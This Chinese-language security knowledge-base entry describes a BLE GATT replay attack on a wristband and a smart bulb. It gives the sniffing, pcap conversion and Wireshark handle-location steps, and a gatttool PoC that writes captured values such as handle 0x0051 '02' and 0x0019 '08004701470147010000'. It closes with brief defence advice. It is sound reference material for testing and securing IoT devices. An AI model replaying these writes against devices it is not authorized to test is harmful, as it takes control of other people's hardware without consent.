---
id: iot-protocol-ble-gatt-write-handle-gatttool-replay
title: BLE GATT 无认证写命令重放（手环/灯泡）：SmartRF 格式嗅探包经 tibble2pcap 转 pcap，Wireshark 定位 ATT Write Command 的 Handle（手环 0x0051 Immediate Alert 0x02；灯泡 0x0019 数据 08004701470147010000），BlueZ gatttool char-write-cmd 直写控制震动/开关变色
type: scenario
domain: iot
path: iot/protocol
technique: ble-gatt-write-command-handle-gatttool-replay
tags:
- iot
- ble
- gatt
- att
- replay
- gatttool
- sniffer
- wristband
- smart-bulb
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1485
  verified_at: '2026-12-21T18:29:41+08:00'
  notes: 已对照原文全文与 12 张图核对，嗅探-转换-定位 Handle-重放的链路与数值均一致；已修正 PoC 中手环与灯泡 gatttool 会话混写（0x0012 与 0x0019 属灯泡会话）并删除设备标识；原文未给受影响版本
url: /docs/iot/protocol/iot-protocol-ble-gatt-write-handle-gatttool-replay/
draft: false
kb_aliases:
- BLE GATT 重放
- gatttool char-write-cmd
- tibble2pcap
- SmartRF 嗅探包转换
- BLE 手环震动控制
- Immediate Alert 0x0051
- BLE 灯泡控制
- ATT Write Command 0x52
---

## 一句话结论

BLE 设备若把控制命令做成 GATT 上的 ATT Write Command 且不做认证/加密，就可以「先嗅探、再重放」：Ubuntu 下 `hcitool lescan` 找设备地址，USB 嗅探器以 SmartRF 格式抓包后 `tibble2pcap` 转成 libpcap，Wireshark 里找到 ATT Write Command（Opcode 0x52）的 Handle 与 Value —— 手环是 Handle 0x0051（Immediate Alert: Alert Level）写 `02`（High Alert）就震动，灯泡是 Handle 0x0019 写 10 字节 `08004701470147010000` 等；随后用 BlueZ 自带的 `gatttool` 连接设备 `char-write-cmd <handle> <value>` 直接重放，无需原厂 App 即可控制。

## 原理

- **GATT 结构**：BLE 连接建立在 GATT 之上，GATT 分 PROFILE / SERVICE / CHARACTERISTIC 三层（一个 PROFILE 含多个 SERVICE，SERVICE 含多个 CHARACTERISTIC），设备用 handle 和 characteristic UUID 区分服务/特征值。
- **ATT Write Command**：ATT 协议里写操作有 Write Command（0x52，无响应）和 Write Request（0x12，有响应）。写命令的值就是设备控制指令。
- **抓包链路**：Ubuntu `hcitool lescan` 扫出设备地址 → USB dongle（BlueZ + 嗅探固件）以 SmartRF `.psd` 格式抓空口包 → `sudo python tibble2pcap.py pass.psd testpass.pcap` 转 libpcap → Wireshark 里看 ATT 层：`Opcode: Write Command (0x52)`、`Handle: 0x0051 (Immediate Alert: Alert Level)`、`Alert Level: High Alert (0x02)`。
- **Alert Level 语义**：蓝牙官方 Immediate Alert 特征值文档：Alert Level uint8，0=No Alert、1=Mild Alert、2=High Alert —— 手环的震动级别就由这个值决定。
- **设备侧**：手环在 Handle 0x0051 上接收 Alert Level；灯泡在 Handle 0x0019 上接收 10 字节 Write Command，数据 `08004701470147010000`，还试了 `08000d07470147010000`、`08004701b223c64c0000` 等值（原文推测某些品牌灯泡变色按 RGB 颜色对照表）。
- **重放**：BlueZ 的 `gatttool -b <MAC> -I` 交互连接后 `char-write-cmd <handle> <value>` 即可直接发写命令（手环 `char-write-cmd 0x0051 02`；灯泡 `char-write-cmd 0x0019 08004701470147010000`，灯泡会话中 `char-write-req 0x0012 00ff0280` 返回 Characteristic value was written successfully）。
- **限制**：原文指出该灯泡做了一些校验——不通过 App 用手机自带 BLE 连接会报「Couldn't pair with ... because of an incorrect PIN or passkey」；LightBlue 能读部分属性但并非全部，对这类设备仍需 gatttool/抓包重放。

## 触发条件

- BLE 设备的控制指令走 GATT Write Command/Write Request，且无认证、无挑战响应、无链路加密要求（或可绕过）。
- 能嗅探到 App 与设备的 BLE 空口通信（USB 嗅探器 SmartRF 格式 + tibble2pcap，或其它 BLE 嗅探方案）。
- 有 BlueZ gatttool（或其它 GATT 客户端）能连接目标设备。
- 知道目标 MAC 地址（hcitool lescan 可扫出）。

## 利用步骤

1. `sudo hcitool lescan` 扫出目标 MAC（如手环 C8:0F:10:5A:88:44、灯泡 68:9E:19:03:79:1E BULB-689E1903791E）。
2. USB 嗅探器以 SmartRF 格式抓 App 与设备的交互包。
3. `sudo python tibble2pcap.py pass.psd testpass.pcap` 转换后用 Wireshark 打开。
4. 过滤 ATT，定位 `Write Command (0x52)` 的 Handle 与 Value：手环 Handle 0x0051、Alert Level High Alert（0x02）；灯泡 Handle 0x0019、Value 08004701470147010000。
5. 按设备分别 `gatttool -b <MAC> -I` → `connect` → 手环会话 `char-write-cmd 0x0051 02`（震动）/ 灯泡会话 `char-write-cmd 0x0019 08004701470147010000`（开关/变色）。
6. 观察设备响应；可换其它 value 测试（08000d07470147010000、08004701b223c64c0000）。

## PoC

```text
$ sudo hcitool lescan
LE Scan ...
C8:0F:10:5A:88:44 (unknown)
68:9E:19:03:79:1E (unknown)
68:9E:19:03:79:1E BULB-689E1903791E

$ sudo python tibble2pcap.py pass.psd testpass.pcap

# 手环会话（C8:0F:10:5A:88:44）：0x0051 Immediate Alert / Alert Level
$ gatttool -b C8:0F:10:5A:88:44 -I
[>] connect
Connection successful
[ ]> char-write-cmd 0x0051 02

# 灯泡会话（68:9E:19:03:79:1E）：0x0019 Write Command
$ gatttool -b 68:9E:19:03:79:1E -I
[ ]> connect
Connection successful
[ ]> char-write-req 0x0012 00ff0280
Characteristic value was written successfully
[ ]> char-write-cmd 0x0019 08004701470147010000
```

Wireshark（ATT 层）：`Opcode: Write Command (0x52)` / `Handle: 0x0051 (Immediate Alert: Alert Level)` / `Alert Level: High Alert (0x02)`；灯泡 `UnknownDirection Write Command, Handle: 0x0019`，Value `08004701470147010000`。

## 变体与关联

- 关联：[[iot-protocol-ble-smart-bulb-att-write-replay]]（nRF Sniffer 抓 ATT Write 重放智能灯泡）、[[iot-protocol-ble-glamoriser-hair-straightener-unauth-temp-control]]（直发器无认证温度控制，含校验计算）、[[iot-protocol-ble-ota-nrf-sniffer-capture]]（BLE 空口抓包）、[[iot-protocol-ble-android-hci-btsnoop-capture]]（Android HCI 日志抓包）。
- 变体：灯泡有校验时（配对 PIN/密钥不匹配）需结合 App 侧密钥或逆向；gatttool 也可换 nRF Connect 等 GATT 客户端。

## 检测与防御

- 控制特征值加认证/加密权限、强制配对绑定；指令加 nonce/时间戳。
- 检测信号：未配对连接直接写控制 handle；同一写命令被重放。
